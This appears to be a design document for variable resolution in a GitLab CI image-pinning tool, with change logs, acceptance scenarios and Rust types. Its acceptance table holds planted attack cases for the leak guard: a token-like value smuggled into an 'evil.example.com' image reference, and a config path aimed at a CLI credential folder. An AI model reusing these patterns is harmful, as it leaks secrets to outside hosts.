# Variable resolution, step 1 — design

Status: design, not built; revision 3. Date: 2026-11-12. Branch `vars` (based on df1
`fda6286`). V1 is built after G1 and the policy design's milestones; its zero-drift
**baseline** is the commit V1a starts from (§15.1). Amends the main spec
`docs/superpowers/specs/2026-11-09-pin-toolkit-design.md` (called *the spec* below; §16 lists
every section it touches). *P §n* cites section n of the sibling policy design
`docs/superpowers/specs/2026-11-12-projects-policy-design.md`; *PDn* its decisions.

## Revision 3 (2026-11-12): change log

Sources, in authority order: the owner's rounds 3 and 4 in `notes.md`; the design review
`design-review.md` (H1, H2, M1–M10, L1–L11, nits); the policy answers
`open-questions-policy.md`; the research `owner-questions-research.md` and `git-lib-eval.md`
(all in `.superpowers/sdd/2026-11-12-variables/`). *designer* = a designer's call, listed in
§13 for the owner to overturn by number.

| # | Finding / decision | Change | By | Where |
|---|---|---|---|---|
| R3-1 | H1 (exfiltration through `sources` + `!reference`) and owner Q1 (leak guard) | (a) local paths in `[plugins.gitlab-ci.sources]` only in the global config or a trusted group config; a repository config may name URLs only (VD48). (b) A local source must be a git checkout whose origin path is the project (VD48). (c) **Leak guard**: a use whose composed text holds text from a followed file is looked up only if its destination is a trusted registry, or with the opt-in `send-followed-text` (one warning per run); else `skipped (… (leak guard))` (VD47). Exfil fixtures S27, S28 with planted violations | owner, review | §2, §5.4, §5.6, §6.1, §9, §10, VD47, VD48 |
| R3-2 | H2 (a checkout read at its working tree, not at the include's ref) and owner Q2 (gix approved) | local sources are read from git objects at the ref with `gix` (no subprocess): `refs/tags/R` → `refs/remotes/origin/R` → `refs/heads/R` → full SHA; no ref → `refs/remotes/origin/HEAD`; not found → next source (API at the ref). No working-tree fallback (VD57). Reftable, SHA-256 and missing objects → next source (VD50) | owner, review, designer | §3, §5.3, §5.4, §6.1, §7, VD40, VD50, VD57 |
| R3-3 | gix ownership (`git-lib-eval.md`) | a checkout not owned by the current user is no local source unless it lies in a `trusted-groups` folder (as git's `safe.directory`) | designer | §6.1, VD49 |
| R3-4 | owner round 4 Q4: downstream pipelines | `trigger: project` downstream pipelines are followed like includes; **the reader rule** is stated once (§5.6, VD53): only non-pull reads block; a downstream pull of the same artifact is a use like any other | owner, designer (depth, CI path) | §5.6, §6.3, §6.8, VD19, VD52, VD53 |
| R3-5 | owner round 3 Q3, review M3 | the project pass runs whatever the variable classes are; with both off, use-site literals such as `image: $REG/app:1.2` are still pinned and definition groups get `skipped (pinning off by …)`. S16 rewritten | owner | §2, §9, VD34 |
| R3-6 | M1 | a sibling checkout is found among the children of the project's trusted group folders (P §9.2 `group_dirs`), not only among the run's repositories; S33 | review | §6.1, VD39 |
| R3-7 | M2 | uses in include entries (component, project + `ref`) read no CI-file variable, so an unreadable or unfollowed include does not skip them; S34 | review | §6.1, VD5 |
| R3-8 | M4 | groups are formed first, then each use is decided; a group whose uses are all `off` gets one `skipped (pinning off by …)` row at its edit site; a mixed group is skipped naming the `off` use; S35 | review | §5.4, §5.6, VD35, VD38 |
| R3-9 | M5 | `follow` cites PD24 (`PIN_TOOLKIT_FOLLOW`, `--no-follow`); S24 covers key, env and flag | review | §9, §16 |
| R3-10 | M6 | one merged milestone order with acceptance scenarios per milestone; baseline = the commit V1a starts from | review | §15.1 |
| R3-11 | M9 | anti-goal reworded: same checkout, configuration **and readable inputs** ⇒ same result; README: `CI_JOB_TOKEN` allowlist; the unreadable-include warning carries the D45 hint | review | §2, §6.1, §16 |
| R3-12 | M10 (a) | `remote:` and `template:` includes are not followed in this version: their pipelines' variable uses are skipped with a warning (VD51; §17 Deferred) | review | §6.1, §6.8, VD51 |
| R3-13 | L1, L2, L3, L4, L5 | P cited by section number; one pass per project, then per plugin (P §5.9); warnings for followed files dedup on (label, message), no line; `uses[].external`; `whose` of a project include uses the §6.5 server (PD38) | review | header, §5.4, §8, VD56 |
| R3-14 | L6, L8, L10 | size and node budget for followed YAML (VD54); a `sources` URL whose host is not in the resolve set makes the include unreadable with a warning, not a fatal config error (VD44); includes are fetched only for pipelines with a `$` target use (VD55) | review | §5.4, §9, VD44, VD54, VD55 |
| R3-15 | L11 | consumers are still not searched; the owner answered with downstream following (R3-4); consumer search is deferred (§17) and stays an open question (§14) | owner, review | §7, §14, §17 |
| R3-16 | owner round 4: trusted registries, end-of-run summary, `--help`/man page, central defaults | owned by the policy design (P §11, §10.6, §12, §7); this document uses its safe set (VD47) and adds `reason_class` (VD56) | owner | §8, §9 |
| R3-17 | owner round 4 Q5 (group configs in CI) | in CI no group folder is used as a source either (P §6.1, PD33); the CI-twin property is restated | owner | §6.1, §10 |
| R3-18 | review nits | new scenarios S27–S43, case rows 58–66, planted violations; reasons for leak-guard and downstream skips fixed verbatim | designer | §2, §6.8, §10 |

New calls are VD47–VD57; revised calls say "(rev. 3)". VD1–VD46 keep their numbers.

## Revision 2 (2026-11-12): change log

Sources: the owner's round-2 and round-2b decisions in `notes.md` (authoritative), the builder
check `builder-check.md` and the answers in `open-questions.md` (all in
`.superpowers/sdd/2026-11-12-variables/`). *owner* = decided by the owner; *orchestrator* =
decided by the orchestrator, the owner did not object. The sibling design
`docs/superpowers/specs/2026-11-12-projects-policy-design.md` (*the policy design*) owns four
topics, which this document references by section name and does not redesign: **Project
boundary** (each git repository is a project; the group config layer), **Pinning categories**
(one rule table: what / where / whose / style / updates), **Defaults** (the one central defaults
table), **Verbosity and warnings** (quiet / default / verbose / debug).

| # | Change | By | Where |
|---|---|---|---|
| C1 | External includes (`project`, `component`, `remote`, `template`) are **followed** (read) by default (`follow`, default on). Sources: `[plugins.gitlab-ci.sources]`, a checkout in the run whose git remote names the project, the GitLab API at the include's ref. Followed files are read-only context. An include that cannot be read prints a warning and skips every variable use of its pipeline, naming the include. Replaces "external includes are opaque" | owner (Q1) | §6.1, §6.6, §6.8 rows 43–47, §7, §12 R1, VD5–VD7, VD39–VD46 |
| C2 | Orphan files that other projects consume stay pinnable; consumers are not searched | owner did not object | §7, VD4 |
| C3 | Each edit site has a class: `literal`, `variable` (the definition holds the whole reference) or `variable-part` (it holds part of it). The two variable classes are `where` values of the policy design's rule table and are **both on by default** (round 2b overrides round 2's "`variable-part` off") | owner (2b) | §5.5, §5.6, §9, VD33–VD35 |
| C4 | Reader rule: a textual `$VAR` read outside the reference still blocks the write. A definition that reads `$D` and is read only by pulled references is part of the same reference (`IMG: "$REG/app:$TAG"`). Any other definition that reads `$D` is a reader (`PUSH_ARGS`), and so is one that nothing in the files reads (it is read through the environment). Readers that only use the environment (`make`, `./build.sh`, testcontainers) become a README caveat, with the hint to switch `variable-part` off | owner (2b), orchestrator | §5.6, §12 R9, VD36 |
| C5 | Values a local run cannot compute (self-managed `CI_REGISTRY`, `CI_DEFAULT_BRANCH`) are unknown in CI too: the CI job env is no longer read | orchestrator | §3, §5.3, §6.5, VD21, VD22 |
| C6 | The live CI Lint oracle is opt-in and does not gate | orchestrator | §10 |
| C7 | A use whose composition fails still blocks every definition it reached | orchestrator (builder gap) | §5.2, §5.6, VD37 |
| C8 | One project pass per (plugin, git repository) | orchestrator (builder gap) | §5.4, §7 |
| C9 | A conflict (`unresolved`) is reported before context, frozen and reader skips | orchestrator (builder gap) | §5.6, VD38 |
| C10 | Q2: `schema_version` stays 1 | owner | §8 |
| C11 | Q3: no keys for a self-managed registry or a relative URL root now | owner | §9 |
| C12 | Q4: the opt-out is the two variable categories (no separate `variables` key), plus `PIN_TOOLKIT_VARIABLES` and `--no-variables` | owner | §9, VD31, VD34 |
| C13 | Q5: no `pipeline-roots` key; the root definition is no longer circular | owner | §6.1, VD4 |
| C14 | Q6: G1 first, as its own milestone, literal hosts only; V1 adds the computed host. The spec's C3b wording on `$CI_SERVER_FQDN` is amended to VD23 | owner | §6.6, §15, §16, VD23 |
| C15 | Error fixed: §9 said the opt-out could be set in "any layer", but the global file has no `[plugins]` table | builder | §9 |
| C16 | New scenarios S17–S26; fixtures, properties and planted violations for C1–C9 | designer | §2, §10 |
| C17 | Each default named here (`follow`, the `variable` and `variable-part` categories) lives in the policy design's central defaults table. This document states values, not where they are coded | owner (2b) | §9 |

VD numbers are stable: a revised call keeps its number and says "(rev. 2)"; new calls are
VD33–VD46. Open questions Q1–Q6 are closed (§14). (Rev. 3 cites the policy design as *P §n*
instead of section names; the four topics it owns are P §5 and §9.1 (project boundary), P §8
(pinning categories), P §7 and §9.5 (defaults), P §10 (verbosity and warnings).)

Inputs, all read in full: owner notes `.superpowers/sdd/2026-11-12-variables/notes.md`; GitLab
research `.superpowers/sdd/2026-11-12-variables/research-gitlab-variables.md` (cited as
*research §n*; its tags [DOC]/[SRC]/[INF] carry over); the owner's
`docs/gitlab-propagation.md` (cited as *propagation*; verified on the owner's GitLab with CI
Lint and job logs), `docs/artifactory-examples.md` (*examples*, Ex1–Ex11),
`docs/artifactory.md`; `docs/artifactory-formalization.md` was used as inspiration only (the
privacy review found unverified claims in it); the spec (§4, §6, §6.9, D1–D72, §14.1); the
code at `fda6286` (`pin-core` `plugin.rs`, `run.rs`, `edit.rs`, `yaml.rs`, `oci/decide.rs`,
`oci/splice.rs`, `report.rs`; `pin-gitlab-ci` `discover.rs`, `policy.rs`, `lib.rs`;
`pin-toolkit` `lib.rs`, `walk.rs`, `config/`). Example names are the anonymised ones
(`registry.example.com`, `teama-…`, `teamc-docker-virtual`, `ghcr.io/someorg`); internal
component names are replaced by roles ("a mirror component").

Marking: *(designer's call: reason)* marks a decision this document makes on its own; §13
collects them as VD1–VD57 so the owner can overturn any one by number. Everything else is
either agreed by the owner (marked *owner*) or a fact with its source.

---

## 0. Summary

Today `image: $GO_IMAGE` is `skipped (unparseable reference)`. In the owner's repositories, most
pulled references sit behind CI variables, so they stay unpinned. Step 1 resolves `$VAR` and
`${VAR}` in what a pipeline **pulls**: `image:`, `services:`, configured `image-paths`, and
component and include references. It writes the pin **where the value is defined**
(`GO_IMAGE: registry.example.com/teamc-docker-virtual/golang:1.26@sha256:…`,
`TAG: "1.2.0@sha256:…"`).

Approach B (*owner*): pin-core gains a format-neutral layer for "where a value comes from"
(`pin_core::origin`) and a whole-project pass (collect, then pin). The core owns composed
values made of parts with exact spans, the one-variable-one-artifact check, the choice of edit
site, routing edits across files, and the report rows. pin-gitlab-ci models GitLab: the files
of a pipeline, merge order, anchors, `extends`, `!reference`, scopes, expansion syntax per
sink, and the predefined `CI_*` values that can be computed offline.

Revision 2 adds three things. External includes are followed (read, never written), so
definitions and readers in components and shared templates count. Each edit site gets a class
(`literal`, `variable`, `variable-part`) that the policy design's category rules switch on or
off. The CI job env is no longer an input, so CI and local runs agree.

Revision 3 makes following safe and exact. Followed text never leaves for a registry outside
the trusted ones without an opt-in (the **leak guard**, VD47). Local checkouts are read at the
include's ref from git objects (VD40). Local source paths come only from trusted configuration
(VD48). Downstream `trigger: project` pipelines are followed, and one **reader rule** decides
every shared definition (VD53). With both variable classes off, use-site literals are still
pinned (VD34).

---

## 1. Intent and why

pin-toolkit pins every reference a CI file pulls to an immutable id. It keeps the readable
version and edits only the bytes of the reference (the spec, §1 and §3). Real pipelines name
their images through variables: a global `GO_IMAGE` used by several jobs (Ex6), an already
pinned `E2E_IMAGE` (Ex5), `TOOLS_IMAGE` in an included file (artifactory.md). The tool
reports these as unparseable today, so the policy "every pulled reference is immutable"
cannot be met in those repositories, and `--check` passes while unpinned images run.

A variable is the natural place to pin: the value is written once and used many times. Pinning
it at the use site would replace `$GO_IMAGE` with a literal and break the reason the variable
exists. The pin therefore goes to the **definition** (*owner*), and that brings three problems
that per-file discovery cannot solve:

1. **Provenance.** The definition is often in another file (a local include), in a template a
   job `extends`, or behind an anchor. Every byte of the resolved reference must map back to
   an exact span, or nothing can be spliced.
2. **Sharing.** One definition can feed several references. Pinning it is right only if every
   reference it feeds is the same artifact and nothing else reads it. A push tag or a script
   that reads the value would break.
3. **GitLab's rules.** Which variable wins depends on scope (job over top-level), file merge
   order, `extends`, `inherit`, and conditions. `include:` entries never see CI-file
   variables (research §3; propagation). `image:` is expanded by the Runner with
   `$NAME`/`${NAME}` only (research §5).

Problems 1 and 2 are not specific to GitLab. Helm values (`image.repository` plus
`image.tag`), Actions `env:`/`matrix`, and the later steps 2 and 3 have the same shape, which is
why the core owns them (§4).

---

## 2. Goals, non-goals, anti-goals

**Goals**

- VG1. Every pulled reference in a gitlab-ci file whose value contains `$NAME`/`${NAME}` ends
  in a reported state that names the variable and, when there is one, the definition.
- VG2. When the variables resolve within the pipeline's files (the repository's CI files plus
  the external includes it follows, §6.1) to one artifact, pin it at
  the definition that holds the reference's end. Pin once per definition. A plain `--update`
  moves the tag at the definition.
- VG3. Resolve the predefined `CI_*` values that can be computed from the git remote and the
  configured GitLab host (§6.5). They work in `include:` entries, where no CI-file variable
  applies.
- VG4. Leave the output for references without variables byte-identical to the baseline
  (rows, edits, exit codes; baseline = the commit V1a starts from, §15.1).
- VG6 (rev. 3). Never send text read from a followed file to a host the user has not trusted,
  unless the user opts in (VD47).
- VG5. Build the core layer so that step 2 (`$[[ inputs.x ]]`) and step 3 (user-defined
  composition recipes) add a part source or an edit policy, not a new mechanism (§11).

**Acceptance scenarios** (each maps to one check in §10; "pinned at D" means one row with
`file:line` = D):

| # | Scenario | Expected |
|---|---|---|
| S1 | top-level `GO_IMAGE: registry.example.com/teamc-docker-virtual/golang:1.26`; two jobs `image: $GO_IMAGE`, one of them in a local include | one row `pinned` at the definition, `variable = GO_IMAGE`, `uses` = both sites; only the definition's bytes change (`…:1.26@sha256:<d>`) |
| S2 | `E2E_IMAGE: …/portal-e2e:pw1.50.0@sha256:<current>`, `image: $E2E_IMAGE` | `ok` at the definition |
| S3 | `TAG: "1.2.0"`, `image: registry.example.com/teama-docker-dev-local/app:$TAG` | pinned at `TAG`: `"1.2.0@sha256:<d>"` (class `variable-part`, on by default) |
| S4 | `TAG` used by `…/app:$TAG` and `…/worker:$TAG` | `unresolved ($TAG is used for different artifacts: …)` at `TAG`; nothing written for it; other rows unaffected; exit 1 |
| S5 | `APP_VERSION` used by an image **and** by a push tag or script (Ex1 shape) | `skipped ($APP_VERSION is also used at f:l (…))` |
| S6 | `image: $DEV_MODEL_VERSION_IMAGE`, name defined nowhere (dotenv or settings; Ex4) | `skipped ($DEV_MODEL_VERSION_IMAGE is not defined in the CI files …)` at the use site |
| S7 | job variable overrides top-level variable of the same name | the job's definition is pinned for that job; the top-level one for the other jobs |
| S8 | `include: - component: $CI_SERVER_FQDN/group/proj/name@1.2.0` | pinned at the use site: `$CI_SERVER_FQDN/group/proj/name@<sha40>  # 1.2.0` (the variable text stays) |
| S9 | `include: - component: …@$REF` with `REF` in `variables:` | `skipped ($REF in include: …)` |
| S10 | `IMG: "$REG/app:$TAG"`, `REG`, `TAG` defined, `image: $IMG`, nothing else reads `IMG` | pinned at `TAG` (the definition that holds the reference's end; `IMG` is part of the same reference, VD36; class `variable-part`) |
| S11 | `--update` on S3 | `updated` at `TAG`: `"1.3.0@sha256:<d'>"` (`variable-part`, default on) |
| S12 | definition in a local include that is not in the run's files | `skipped ($X is defined in f, which is not in this run's files)` at the use site; nothing written |
| S13 | `.gitlab-ci.yml` of this repository (`$[[ inputs.release-tag … ]]`) | `skipped` (step 2 reason), `--check` stays green |
| S14 | references without variables in all existing fixtures | byte-identical output to the baseline (§15.1) |
| S15 | second run on any pinned fixture | 0 edits; every row `ok`/`skipped` |
| S16 | (rev. 3, *owner* Q3) both variable classes off: a category rule, `PIN_TOOLKIT_VARIABLES=false` or `--no-variables`; fixture with S1, S3 and `image: $REG/app:1.2` | `GO_IMAGE` and `TAG`: `skipped (pinning off by <rule>)` at the definition; `$REG/app:1.2` `pinned` at the use site; references without variables byte-identical to the baseline |
| S17 | S3 plus S1 in one file, rule `where = variable-part` → `off` | `TAG` skipped (reason text per the policy design); `GO_IMAGE` still `pinned` |
| S18 | `PUSH_ARGS: "--destination registry.example.com/teama-docker-dev-local/app:$TAG"` read by `script:`, and `image: …/app:$TAG` | `skipped ($TAG is also used at f:l ($PUSH_ARGS))` at `TAG` |
| S19 | `TC_IMAGE: "registry.example.com/teama-docker-dev-local/app:$TAG"` that nothing in the CI files reads, and `image: …/app:$TAG` | `skipped ($TAG is also used at f:l ($TC_IMAGE, read only through the environment))` |
| S20 | `image: reg/app:$V-$CI_COMMIT_TAG` and `image: reg/app:$V` | `skipped ($V is also used at f:l, which cannot be resolved ($CI_COMMIT_TAG is set at run time))` at `V` |
| S21 | group folder with repositories `app` and `lib` (origin `…/teama/ci-lib`); `app` defines `TAG`, uses `…/app:$TAG` and includes `{project: teama/ci-lib, file: build.yml}`, whose job runs `echo $TAG` | `lib` is read at `refs/remotes/origin/HEAD` (rev. 3; rev. 2: its working tree); at `TAG`: `skipped ($TAG is also used at teama/ci-lib:build.yml:7 (script))`; `lib`'s bytes are unchanged by `app`'s pass |
| S22 | S21 without `lib` checked out; GitLab host configured | one Files API request for `build.yml` (`ref=HEAD`); the same row as S21 |
| S23 | an external include that cannot be read (404, no credentials, `~latest`) | one warning naming the include; every variable use of that pipeline `skipped (include <label> could not be read (<msg>))`; references without variables as without the include |
| S24 | S21 with `follow = false`; also with `PIN_TOOLKIT_FOLLOW=false` and with `--no-follow` (rev. 3, M5) | every variable use of `app`'s pipeline `skipped (include teama/ci-lib:build.yml is not followed (follow = false))`; no request, no warning; the three variants give equal output |
| S25 | `TAG` used for two artifacts, defined in a context file | `unresolved ($TAG is used for different artifacts: …)` at the first use site in the run (the conflict wins over the context skip) |
| S26 | S1 and S8 run with `GITLAB_CI`, `CI_REGISTRY`, `CI_DEFAULT_BRANCH`, `CI_PROJECT_*` in the env | output equal to the run without them |
| S27 | (rev. 3, H1 a) repository config `[plugins.gitlab-ci.sources] "x/y" = "../../.config/glab-cli"` | that project: config error naming the file and key (`local paths in [plugins.gitlab-ci.sources] are allowed only in the global config or a trusted group config`), its files not processed, exit 2 at the end (P §5.8); other projects run |
| S28 | (rev. 3, H1 c) followed `teama/ci-lib:vars.yml` (API, wiremock) defines `T: glpat-secret`; run file `image: evil.example.com/x:$T-1`; stub registry for `evil.example.com` | `skipped (text from teama/ci-lib:vars.yml would be sent to evil.example.com, which is not a trusted registry (leak guard))` at the use site; the stub receives no request; one summary entry, class `trust` |
| S29 | followed component defines `REG: registry.example.com/teamc-docker-virtual`; `image: $REG/golang:1.26`; global `trusted-registries = ["registry.example.com/teamc-docker-virtual"]` | `pinned` at the use site; no warning |
| S30 | S28 with `--send-followed-text` (also env, global key) | the lookup runs; one warning `send-followed-text is on: text from followed files was sent to evil.example.com` |
| S31 | (rev. 3, H2) local source `lib` (trusted group): tag `v1` at commit c1 holds `TAG_READER: echo $TAG` in `build.yml`; the working tree and `HEAD` do not; `app` includes `{project: teama/ci-lib, ref: v1, file: build.yml}` | `skipped ($TAG is also used at teama/ci-lib@v1:build.yml:3 (script))`; the `verbose` note names the directory, `refs/tags/v1` and c1 |
| S32 | global `sources` maps `teama/ci-lib` to a directory whose origin is `teama/other` | warning `sources entry teama/ci-lib: <dir> is not a checkout of teama/ci-lib`; the API is asked instead (wiremock: one request) |
| S33 | (M1) S21 run inside `app` only (the group folder is in `trusted-groups`) | same rows as S21; `lib` read from the group folder; no API request |
| S34 | (M2) `include: - component: $CI_SERVER_FQDN/g/p/n@1.2.0` in a pipeline with an unreadable external include | the component is `pinned` as in S8; the pipeline's image variable uses are skipped (VD5) |
| S35 | (M4) `TAG` read by `image: …/app:$TAG` and by `services: […/app:$TAG]`, rule `what = "gitlab-ci:service", style = "off"` | `skipped ($TAG is also used at f:l (pinning off by pin.rules[0] in repo))` at `TAG` |
| S36 | (owner round 4) A: `APP_VERSION: "1.2.0"`, `image: …/app:$APP_VERSION`, job `trigger: {project: teama/b}`; B's `.gitlab-ci.yml` (sibling): `image: …/app:$APP_VERSION` | `pinned` at A's `APP_VERSION`; `uses` lists A's site and `teama/b:.gitlab-ci.yml:4` (`external: true`); B unchanged |
| S37 | S36 where B also runs `script: docker push …/app:$APP_VERSION` | `skipped ($APP_VERSION is also used at teama/b:.gitlab-ci.yml:9 (script))` |
| S38 | S36 where B cannot be read | `skipped ($APP_VERSION is also used at f:l (forwarded to downstream teama/b, which could not be read))`; one warning |
| S39 | (L10) a pipeline with an external include and no target use containing `$` | no fetch, no warning, rows as without following |
| S40 | (M10 a) `include: - template: Security/SAST.gitlab-ci.yml` with `image: $GO_IMAGE` | `skipped (include template:Security/SAST.gitlab-ci.yml is not followed in this version)`; one warning |
| S41 | a sibling checkout owned by another user (pure predicate), outside / inside a `trusted-groups` folder | not a source (warning, API asked) / a source |
| S42 | a sibling checkout with `extensions.refStorage = reftable`, or with the include's blob missing (partial clone) | not a source (`verbose` note); the API is asked |
| S43 | (L6) a followed file whose alias expansion exceeds the node budget | that include unreadable (`too large`); its pipeline's variable uses skipped |

**Non-goals (step 1)**

- Settings, group, instance, pipeline, trigger, schedule, manual and dotenv variables. They are
  skipped with a reason that names the variable (*owner*). The tool does not read them over
  the API.
- Writing into followed external files, or searching other projects for readers of this
  project's variables (consumers of an orphan template, §7). (rev. 2: external includes are
  now read, §6.1. Rev. 3: downstream `trigger: project` pipelines are read too, §6.3;
  consumer search is deferred, §17.)
- (rev. 3) Following `remote:` and `template:` includes (§17); child pipelines keep VD19.
- `$[[ inputs.x ]]` (step 2) and composition recipes such as `source_registry` +
  `source_image` + `source_tag` → `source_digest` (step 3). §11 only shows that they fit.
- Modelling `rules:if` truth, `workflow:rules`, or which jobs run.
- Shell semantics in `script:`. A variable read there counts as a non-image use (§5.6).
- Helm charts in variables (`UPSTREAM_CHART_REPO`, Ex1 and Ex11): they wait for M7 and M8.
- Reading predefined values from the CI job env (rev. 2, §6.5).

**Anti-goals** (each one is a failure; added to the spec's list)

- Writing a pin into a variable that something other than the same pulled artifact reads: a
  push destination, a tag that is built, a script, or another image.
- Pinning a push target. Step 1 targets only pull positions. A variable that also feeds a push
  position is skipped by the sharing rule (§5.6).
- Writing into a file the user did not select (context files and followed external files,
  §7).
- A different result for the same checkout, configuration and **readable inputs** in CI and
  locally (rev. 2; rev. 3, M9: a `CI_JOB_TOKEN` reads only public, internal or allowlisted
  projects, so a followed file may be readable locally and not in CI; the warning says so).
- (rev. 3) Sending text from a followed file to a registry or host that is not trusted,
  without the user's opt-in (VD47); reading a local directory as a source because a
  repository's own config says so (VD48).
- Guessing a GitLab instance, a registry host or a run-time value.
- Changing the output for any reference that has no variable (VG4).

---

## 3. Constraints

| Constraint | Source | Consequence |
|---|---|---|
| Byte-exact, idempotent edits; untouched bytes identical | spec §2 | every edit is a `Splice` inside one scalar token of one file; a definition edit appends or replaces bytes inside the value. A second run sees `…@sha256:` and reports `ok` |
| One read and one write per file (spec G3) | spec §2 | the run reads every file once, context and followed files included, and writes each run file at most once. A file that several passes need (a sibling checkout followed by another repository) is read once per run (VD43) |
| No secrets in files, logs, report or store | spec §2, §7.3 | the `origin` URL loses its userinfo when parsed (in CI it carries `gitlab-ci-token:<token>@`). The project pass reads no process env (rev. 2, §6.5). Followed files are fetched under the existing credential rules (D31, D37, D45) and are never stored or logged raw. Reasons quote variable **names** and parsed references, never raw variable values |
| No process env in pin-core | spec §7.1 (`Process::from_os` is the only reader) | `ProjectEnv` carries no env map (rev. 2). The host chain (D40) is built from `Process` as today |
| `scan` stays pure (D10); plugins resolve only via `Ctx` (D38) | spec | the project pass is pure over texts given to it (an injected file reader, §5.3). Network calls happen only through `Ctx`: in `resolve_use`, and in the follow phase that fetches external includes before the pass (§5.4) |
| One file = one plugin (D11) | spec | a project pass belongs to one plugin. Context files are read for that plugin only and are never claimed or written |
| Exit codes 0/1/2 and JSON `schema_version: 1` | spec §6.4, §6.5 | no new status. The conflict is `unresolved` (exit 1). Two optional row keys are added and v1 stays (VD20, §8) |
| Performance | owner | no network request beyond today's for the same set of artifacts (memo, one decision per edit site), plus, with `follow` on, at most one request per distinct external file per run (memoised; at most 150 per pass, VD45), and only for pipelines with a target use containing `$` (rev. 3, VD55). Local work is linear in file size plus jobs × referenced names, with composition memoised per (scope, name); followed files have a size and node budget (VD54) |
| No new runtime tools | spec §2 | no `git` subprocess: `.git/config` is parsed (VD24); (rev. 3, *owner* Q2) local sources are read from git objects in process with `gix` 0.90, `default-features = false`, `features = ["sha1"]` (+121 crates, about +860 KB; `Zlib` added to `deny.toml`'s licence list). No Ruby |
| Untrusted input (rev. 3) | review H1, owner Q1 | a repository's config and CI files are written by whoever controls the repository; they may not widen what is read (VD48) or where followed text is sent (VD47) |

---

## 4. Approaches

| | A: plugin-only | **B: core layer + GitLab semantics (chosen, *owner*)** | C: GitLab CI Lint API |
|---|---|---|---|
| Idea | pin-gitlab-ci resolves variables itself, inside today's per-file `pin_file` | pin-core: composed values with spans, project pass, sharing check, edit routing, rows. Plugin: GitLab scoping, merge, expansion, `CI_*` | send the config to `POST /projects/:id/ci/lint` and read `merged_yaml` and the jobs |
| Cross-file edits | impossible: `Finding.edits` are splices of the scanned file, and `pin_file` writes one file | native: every edit carries its `FileId` | not at all: the result has no positions (research §8) |
| Sharing check | per plugin, re-implemented later by helm (values) and actions (`env`) | once, in core | not possible without provenance |
| Offline, pure scan | yes | yes | no: network, token and project context on every run. Breaks D10 and orphan templates |
| Fidelity | same model as B | GitLab rules modelled, checked against Lint in live tests | exact for merge. Variables still unexpanded (`image:` is expanded by the Runner). Uses the real settings variables, which is out of scope anyway |
| Verdict | rejected: cannot write a definition in another file without breaking D11 or `pin_file`, and the next plugins would duplicate the core of it | **chosen** | rejected as the engine; **used as the oracle** in live tests (§10) |

Revision 2: following external includes (§6.1) adds network reads to B. They go through `Ctx`
in a phase before the pass; the pass itself stays pure over the files it is given (§5.4).

A narrower variant, resolving only variables defined in the same file, was rejected too.
Definitions usually live in the main file or a variables include, and the uses live in other
includes (*examples*).

How B relates to D10 ("no core `Reference`/`PinStyle` enum"): the core gets a model of
**provenance**: text pieces and where they are written. It gets no model of artifacts. What a
reference is, how it is pinned, and the pin style stay plugin and resolver policy (`decide_image`,
component policy). D10 is refined, not reversed (VD1).

---

## 5. Core model (pin-core)

### 5.1 Vocabulary

- **Definition**: a place that gives a name a value: a scalar with a byte span (a GitLab
  `variables:` entry; later an input default, a values key, an `env:` entry).
- **Part**: a piece of a composed value. Either **literal** text in a scalar (the use site, or
  inside a definition's value), a **variable**, which is a definition's own composed value,
  or **computed** text that the plugin derives (a predefined `CI_*`) and that is never editable.
- **Composed value**: a sequence of parts. Its text is the concatenation. The reference that
  is resolved is the composed text of a use.
- **Use**: a target position (image, service, image-path, include component or project) that
  produces a composed value in one evaluation context (a job). The same use site evaluated in
  three jobs gives three uses.
- **Occurrence**: any other `$NAME` that reads a definition: `script:`, `rules:`, another
  key, a push input, a trigger that forwards variables, a disabled kind, an ignored
  reference, a use whose category rule is `off` (VD35), a definition that reads it and is not
  part of the same reference (VD36). A use that cannot be composed also blocks what it read
  (VD37).
- **Followed file** (rev. 2): an external include read as context (§6.1), or (rev. 3) a file
  of a downstream pipeline (§6.3). Its sites appear in `uses` and reasons under a label
  (VD42); it is never written.
- **Followed text** (rev. 3): a `Part::Literal` whose site lies in a followed file. A use whose
  composed text holds followed text is subject to the leak guard (VD47).
- **Edit site**: the one scalar that receives the pin for a use. It is the scalar that holds
  the **last character** of the composed text, the *tail leaf* (§5.5). It is a definition or
  the use site itself.
- **Group**: all uses with the same edit site. One group gives one decision and one row.

### 5.2 Types (new module `pin_core::origin`, no feature gate, pure)

```rust
/// A file of one project pass (index into the pass's file table).
#[derive(Copy, Clone, Debug, PartialEq, Eq, PartialOrd, Ord, Hash)]
pub struct FileId(pub u32);

/// A scalar token in a file.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Site {
    pub file: FileId,
    /// 0-based line of `span.start`.
    pub line: usize,
    /// Byte range of the token, quotes included (as `yaml::ScalarRef::span`).
    pub span: Range<usize>,
    /// Byte range of the value inside the token when those bytes equal the decoded value
    /// (plain or quoted, no escape, no `''`, one line); `None` = never edited inside.
    pub verbatim: Option<Range<usize>>,
    /// A trailing comment may go at the end of `line` (today's `PinTarget::comment_ok`).
    pub comment_ok: bool,
}

#[derive(Copy, Clone, Debug, PartialEq, Eq, PartialOrd, Ord, Hash)]
pub struct DefId(pub u32);

pub struct Definition {
    pub id: DefId,
    pub name: String,
    /// The value scalar (hash form: the `value:` scalar).
    pub at: Site,
    /// For reasons: "top-level", "job build", "hidden job .tpl", …
    pub scope: String,
    /// `Some(reason)`: never an edit site (`options:`, block/multi-line scalar, a
    /// conditionally included file, …). Uses whose tail is here are skipped with `reason`;
    /// values that cannot be read at all (matrix, typed plain scalar) fail composition.
    pub frozen: Option<String>,
}

pub enum Part {
    /// Text of scalar `at`; `range` indexes its decoded value.
    Literal { at: Site, range: Range<usize>, text: String },
    /// A definition's composed value, read at a `$NAME`.
    Var { def: DefId, parts: Vec<Part> },
    /// Computed by the plugin (a predefined variable, a separator); never edited.
    Computed { name: String, value: String },
}

pub struct Composed { pub parts: Vec<Part> }

impl Composed {
    pub fn text(&self) -> String;
    /// Every definition reached, transitively.
    pub fn defs(&self) -> BTreeSet<DefId>;
    /// The non-empty leaf holding the last character, with the definitions it was read
    /// through (outermost first); `None` for an empty text.
    pub fn tail(&self) -> Option<Leaf<'_>>;
    /// The splice replacing `range` of `text()` with `with`. `range` must lie inside one
    /// `Literal` leaf (an insertion at k belongs to the leaf that ends at k, so k = len
    /// is the tail) whose site is verbatim; byte = `verbatim.start` + offset in the
    /// decoded value. Else `Err(reason)`.
    pub fn splice(&self, range: Range<usize>, with: &str) -> Result<(FileId, Splice), String>;
}

pub enum Leaf<'a> {
    Literal { at: &'a Site, range: Range<usize>, text: &'a str, via: Vec<DefId> },
